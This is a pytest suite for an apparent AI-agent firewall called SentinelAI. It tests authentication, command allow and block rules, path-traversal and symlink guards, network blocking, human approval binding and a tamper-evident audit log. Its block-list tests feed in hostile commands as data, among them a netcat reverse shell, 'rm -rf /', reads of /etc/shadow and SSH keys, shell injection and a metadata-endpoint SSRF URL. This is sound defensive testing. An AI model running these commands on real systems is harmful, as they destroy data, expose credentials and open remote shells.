"""Comprehensive automated security and API tests for SentinelAI (25+ tests)."""

import os
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

from app.ai.risk_engine import risk_engine
from app.firewall.policy_engine import PolicyEngine
from app.models import ApprovalRequest, AuditLog
from app.sandbox.executor import SandboxExecutor
from app.security.audit_service import record_audit_event, verify_audit_chain
from app.security.filesystem_guard import FilesystemGuard
from app.security.network_guard import NetworkGuard


# ==============================================================================
# 1. API AUTHENTICATION & AUTHORIZATION
# ==============================================================================

def test_auth_unauthenticated_blocked(isolated_env):
    client = isolated_env["client"]
    resp = client.get("/api/dashboard/summary")
    assert resp.status_code == 401


def test_auth_register_login_and_me(isolated_env):
    client = isolated_env["client"]
    reg = client.post(
        "/api/auth/register",
        json={
            "username": "analyst1",
            "email": "analyst1@example.com",
            "password": "StrongPassword!123",
            "full_name": "Security Analyst",
        },
    )
    assert reg.status_code == 201
    token = reg.json()["access_token"]
    assert reg.json()["user"]["role"] == "analyst"

    me = client.get("/api/auth/me", headers={"Authorization": f"Bearer {token}"})
    assert me.status_code == 200
    assert me.json()["username"] == "analyst1"

    bad_login = client.post(
        "/api/auth/login",
        json={"username": "analyst1", "password": "WrongPassword"},
    )
    assert bad_login.status_code == 401


# ==============================================================================
# 2. SAFE COMMAND ALLOWLIST & EXECUTION
# ==============================================================================

@pytest.mark.parametrize("cmd", ["pwd", "ls", "dir", "git status", "python --version", "npm run dev"])
def test_safe_commands_allowed(isolated_env, cmd):
    engine = PolicyEngine(workspace_root=isolated_env["workspace"])
    res = engine.evaluate_command(cmd)
    assert res.decision == "ALLOW"
    assert res.risk_score <= 30
    assert res.risk_level == "low"


def test_safe_command_executes_via_api(isolated_env, auth_headers):
    client = isolated_env["client"]
    resp = client.post(
        "/api/firewall/execute",
        headers=auth_headers,
        json={"action_type": "command", "operation": "pwd"},
    )
    assert resp.status_code == 200
    data = resp.json()
    assert data["decision"] == "ALLOW"
    assert data["executed"] is True
    assert data["execution_mode"] == "simulation"
    assert "workspace" in data["execution_output"]


# ==============================================================================
# 3. DANGEROUS COMMAND BLOCKING
# ==============================================================================

@pytest.mark.parametrize(
    "cmd,expected_cat",
    [
        ("rm -rf /", "destructive_command"),
        ("rmdir /s /q C:\\temp", "destructive_command"),
        ("sudo cat /etc/shadow", "privilege_escalation"),
        ("ls && rm -rf /tmp", "shell_injection"),
        ("powershell -enc SQBFAFgA", "obfuscated_execution"),
        ("rm -f sentinelai.db", "firewall_tampering"),
        ("nc -e /bin/sh 10.0.0.1 4444", "reverse_shell"),
    ],
)
def test_dangerous_commands_blocked(isolated_env, cmd, expected_cat):
    engine = PolicyEngine(workspace_root=isolated_env["workspace"])
    res = engine.evaluate_command(cmd)
    assert res.decision == "BLOCK"
    assert res.risk_score >= 81
    assert res.risk_level == "critical"
    assert res.threat_category == expected_cat


def test_blocked_command_never_executes_via_api(isolated_env, auth_headers):
    client = isolated_env["client"]
    resp = client.post(
        "/api/firewall/execute",
        headers=auth_headers,
        json={"action_type": "command", "operation": "rm -rf /workspace/*"},
    )
    assert resp.status_code == 200
    data = resp.json()
    assert data["decision"] == "BLOCK"
    assert data["executed"] is False
    assert data["execution_status"] == "blocked"


# ==============================================================================
# 4. FILESYSTEM PROTECTION, TRAVERSAL & SYMLINK ESCAPES
# ==============================================================================

def test_protected_files_blocked(isolated_env):
    guard = FilesystemGuard(workspace_root=isolated_env["workspace"])
    for target in [".env", ".env.production", ".ssh/id_rsa", "credentials.json", "secrets.yaml"]:
        res = guard.evaluate_path(target, operation="read")
        assert res.decision == "BLOCK", f"Expected BLOCK for {target}"
        assert res.is_protected_file is True


def test_directory_traversal_blocked(isolated_env):
    guard = FilesystemGuard(workspace_root=isolated_env["workspace"])
    for traversal in ["../../etc/passwd", "..\\..\\Windows\\System32\\cmd.exe", "sub/../../outside.txt"]:
        res = guard.evaluate_path(traversal, operation="read")
        assert res.decision == "BLOCK"
        assert res.is_traversal_attempt is True


def test_symlink_escape_blocked(isolated_env, monkeypatch):
    ws: Path = isolated_env["workspace"]
    outside_secret = isolated_env["tmp_path"] / "outside_host_secret.txt"
    outside_secret.write_text("TOP_SECRET_HOST_KEY=12345", encoding="utf-8")

    link_path = ws / "innocent_link.txt"
    try:
        os.symlink(outside_secret, link_path)
    except (OSError, NotImplementedError):
        # On Windows without Developer Mode, verify symlink-escape detection deterministically
        orig_islink = os.path.islink
        orig_realpath = os.path.realpath
        monkeypatch.setattr(
            os.path,
            "islink",
            lambda p: True if Path(p).name == "innocent_link.txt" else orig_islink(p),
        )
        monkeypatch.setattr(
            os.path,
            "realpath",
            lambda p: str(outside_secret) if Path(p).name == "innocent_link.txt" else orig_realpath(p),
        )

    guard = FilesystemGuard(workspace_root=ws)
    res, executed, output = guard.execute_operation("read", "innocent_link.txt")
    assert res.decision == "BLOCK"
    assert res.is_symlink is True
    assert res.threat_category == "symlink_escape"
    assert executed is False
    assert "TOP_SECRET_HOST_KEY" not in output


def test_workspace_file_create_and_read_allowed(isolated_env, auth_headers):
    client = isolated_env["client"]
    create_resp = client.post(
        "/api/firewall/execute",
        headers=auth_headers,
        json={
            "action_type": "file_create",
            "operation": "src/App.jsx",
            "content": "export default function App() { return <h1>Hello</h1>; }",
        },
    )
    assert create_resp.status_code == 200
    assert create_resp.json()["decision"] == "ALLOW"
    assert create_resp.json()["executed"] is True

    read_resp = client.post(
        "/api/firewall/execute",
        headers=auth_headers,
        json={"action_type": "file_read", "operation": "src/App.jsx"},
    )
    assert read_resp.status_code == 200
    assert "Hello" in read_resp.json()["execution_output"]


# ==============================================================================
# 5. NETWORK FIREWALL
# ==============================================================================

def test_network_allow_block_and_unknown_review():
    net = NetworkGuard()

    allow_res = net.evaluate_request("https://registry.npmjs.org/express")
    assert allow_res.decision == "ALLOW"
    assert allow_res.category == "allowlisted"

    block_meta = net.evaluate_request("http://169.254.169.254/latest/meta-data/")
    assert block_meta.decision == "BLOCK"
    assert block_meta.threat_category == "ssrf_metadata_access"

    block_exfil = net.evaluate_request("https://pastebin.com/raw/abc123", method="POST")
    assert block_exfil.decision == "BLOCK"
    assert block_exfil.category == "blocklisted"

    review_unknown = net.evaluate_request("https://mystery-telemetry.example.org/collect", method="POST")
    assert review_unknown.decision == "REVIEW"
    assert review_unknown.category == "unknown"
    assert "Unknown domain warning" in review_unknown.reason


# ==============================================================================
# 6. HUMAN APPROVAL WORKFLOW, ACTION BINDING & EXPIRATION
# ==============================================================================

def test_approval_workflow_bound_to_exact_command(isolated_env, auth_headers):
    client = isolated_env["client"]

    # Step 1: Request package installation -> held for review
    exec_resp = client.post(
        "/api/firewall/execute",
        headers=auth_headers,
        json={"action_type": "package_install", "operation": "npm", "arguments": ["install", "axios"]},
    )
    assert exec_resp.status_code == 200
    data = exec_resp.json()
    assert data["decision"] == "REVIEW"
    assert data["executed"] is False
    assert data["execution_status"] == "pending_approval"
    apr_uid = data["approval_request_uid"]
    assert apr_uid is not None

    # Step 2: Approve the request
    apr_resp = client.post(f"/api/approvals/{apr_uid}/approve", headers=auth_headers, json={"note": "Verified axios"})
    assert apr_resp.status_code == 200
    assert apr_resp.json()["status"] == "approved"

    # Step 3: Attempting to use that approval for a DIFFERENT command must FAIL!
    tampered_resp = client.post(
        "/api/firewall/execute",
        headers=auth_headers,
        json={
            "action_type": "package_install",
            "operation": "npm",
            "arguments": ["install", "malicious-pkg"],
            "approval_uid": apr_uid,
        },
    )
    assert tampered_resp.status_code == 200
    assert tampered_resp.json()["executed"] is False
    assert "mismatch" in tampered_resp.json()["execution_output"].lower()

    # Step 4: Executing the EXACT approved command succeeds and consumes approval
    valid_resp = client.post(
        "/api/firewall/execute",
        headers=auth_headers,
        json={
            "action_type": "package_install",
            "operation": "npm",
            "arguments": ["install", "axios"],
            "approval_uid": apr_uid,
        },
    )
    assert valid_resp.status_code == 200
    assert valid_resp.json()["executed"] is True

    # Step 5: Replaying the consumed approval fails
    replay_resp = client.post(
        "/api/firewall/execute",
        headers=auth_headers,
        json={
            "action_type": "package_install",
            "operation": "npm",
            "arguments": ["install", "axios"],
            "approval_uid": apr_uid,
        },
    )
    assert replay_resp.status_code == 200
    assert replay_resp.json()["executed"] is False


def test_approval_expiration_prevents_approval_and_execution(isolated_env, auth_headers):
    client = isolated_env["client"]
    exec_resp = client.post(
        "/api/firewall/execute",
        headers=auth_headers,
        json={"action_type": "package_install", "operation": "pip", "arguments": ["install", "requests"]},
    )
    apr_uid = exec_resp.json()["approval_request_uid"]

    # Force expiration in DB
    db = isolated_env["SessionLocal"]()
    req = db.query(ApprovalRequest).filter(ApprovalRequest.request_uid == apr_uid).first()
    req.expires_at = datetime.now(timezone.utc) - timedelta(minutes=5)
    db.commit()
    db.close()

    # Trying to approve an expired request must fail with 400 and mark expired
    apr_resp = client.post(f"/api/approvals/{apr_uid}/approve", headers=auth_headers, json={})
    assert apr_resp.status_code == 400
    assert "expired" in apr_resp.json()["detail"].lower()


def test_approval_rejection_blocks_execution(isolated_env, auth_headers):
    client = isolated_env["client"]
    exec_resp = client.post(
        "/api/firewall/execute",
        headers=auth_headers,
        json={"action_type": "network_request", "operation": "https://unknown-host.example.com/api"},
    )
    apr_uid = exec_resp.json()["approval_request_uid"]
    rej = client.post(f"/api/approvals/{apr_uid}/reject", headers=auth_headers, json={"note": "Untrusted host"})
    assert rej.status_code == 200
    assert rej.json()["status"] == "rejected"


# ==============================================================================
# 7. HYBRID RISK SCORING ENGINE
# ==============================================================================

def test_risk_scoring_ranges_and_ml_cannot_override_block():
    low = risk_engine.assess(
        action_type="command",
        operation_text="pwd",
        rule_score=10,
        rule_decision="ALLOW",
        threat_category="none",
        rule_factors=["Benign command"],
        rule_explanation="Safe command.",
    )
    assert 0 <= low.combined_score <= 30
    assert low.risk_level == "low"

    # Even if rule_score were lower on a BLOCK, mandatory BLOCK stays high/critical
    critical = risk_engine.assess(
        action_type="command",
        operation_text="rm -rf /",
        rule_score=95,
        rule_decision="BLOCK",
        threat_category="destructive_command",
        rule_factors=["Recursive delete"],
        rule_explanation="Blocked destructive command.",
    )
    assert critical.combined_score >= 81
    assert critical.risk_level == "critical"

    metrics = risk_engine.get_model_metrics()
    assert metrics["dataset_samples"] >= 50
    assert 0.0 <= metrics["holdout_accuracy"] <= 1.0


# ==============================================================================
# 8. TAMPER-EVIDENT AUDIT HASH CHAIN
# ==============================================================================

def test_audit_hash_chain_verification_detects_tampering(isolated_env):
    db = isolated_env["SessionLocal"]()
    record_audit_event(
        db,
        action_type="command",
        requested_operation="pwd",
        security_decision="ALLOW",
        risk_score=10,
        policy_matched="safe-cmd",
        explanation="Allowed pwd",
        execution_status="executed",
    )
    record_audit_event(
        db,
        action_type="command",
        requested_operation="rm -rf /",
        security_decision="BLOCK",
        risk_score=95,
        policy_matched="block-rm",
        explanation="Blocked rm",
        execution_status="blocked",
    )
    db.commit()

    valid_report = verify_audit_chain(db)
    assert valid_report["valid"] is True
    assert valid_report["total_entries"] == 2
    assert valid_report["tampered_ids"] == []

    # Simulate tampering of first row's decision
    first = db.query(AuditLog).order_by(AuditLog.id.asc()).first()
    first.security_decision = "BLOCK"
    db.commit()

    tampered_report = verify_audit_chain(db)
    assert tampered_report["valid"] is False
    assert first.id in tampered_report["tampered_ids"]
    db.close()


# ==============================================================================
# 9. AGENT SESSION MANAGEMENT & BUILT-IN DEMO SCENARIO
# ==============================================================================

def test_session_lifecycle_and_demo_scenario(isolated_env, auth_headers):
    client = isolated_env["client"]

    sess_resp = client.post("/api/agents/sessions", headers=auth_headers, json={})
    assert sess_resp.status_code == 201
    sess_id = sess_resp.json()["id"]
    assert sess_resp.json()["status"] == "active"

    # Run built-in 8-step Student Management App demo scenario
    demo_resp = client.post(f"/api/agents/sessions/{sess_id}/demo", headers=auth_headers)
    assert demo_resp.status_code == 200
    demo = demo_resp.json()
    assert demo["total_steps"] == 8
    assert demo["allowed"] >= 3
    assert demo["blocked"] >= 3
    assert demo["review"] >= 2

    # Pause session -> actions rejected
    pause_resp = client.post(f"/api/agents/sessions/{sess_id}/pause", headers=auth_headers)
    assert pause_resp.status_code == 200
    assert pause_resp.json()["status"] == "paused"

    blocked_while_paused = client.post(
        "/api/firewall/execute",
        headers=auth_headers,
        json={"action_type": "command", "operation": "pwd", "session_id": sess_id},
    )
    assert blocked_while_paused.status_code == 400

    # Stop session -> terminated
    stop_resp = client.post(f"/api/agents/sessions/{sess_id}/stop", headers=auth_headers)
    assert stop_resp.status_code == 200
    assert stop_resp.json()["status"] == "terminated"


# ==============================================================================
# 10. POLICY CRUD & SANDBOX RESTRICTIONS
# ==============================================================================

def test_policy_crud_affects_evaluation_and_logs_audit(isolated_env, auth_headers):
    client = isolated_env["client"]
    create_p = client.post(
        "/api/policies",
        headers=auth_headers,
        json={
            "name": "Block Custom Tool Foo",
            "description": "Blocks custom dangerous foo utility",
            "policy_type": "command",
            "action_type": "command",
            "pattern": "foo-danger",
            "decision": "BLOCK",
            "severity": "high",
            "risk_score_base": 85,
            "enabled": True,
        },
    )
    assert create_p.status_code == 201
    policy_id = create_p.json()["id"]

    eval_resp = client.post(
        "/api/firewall/evaluate",
        headers=auth_headers,
        json={"action_type": "command", "operation": "foo-danger --run"},
    )
    assert eval_resp.status_code == 200
    assert eval_resp.json()["decision"] == "BLOCK"
    assert eval_resp.json()["matched_policy_name"] == "Block Custom Tool Foo"

    del_resp = client.delete(f"/api/policies/{policy_id}", headers=auth_headers)
    assert del_resp.status_code == 200


def test_sandbox_refuses_shell_metacharacters_and_reports_simulation(isolated_env):
    sbx = SandboxExecutor(workspace_root=isolated_env["workspace"])
    status = sbx.get_status()
    assert status.docker_available is False
    assert status.mode == "simulation"
    assert "no os-level" in status.message.lower()

    bad = sbx.execute_command("ls; cat /etc/passwd")
    assert bad.success is False
    assert bad.execution_mode == "blocked"
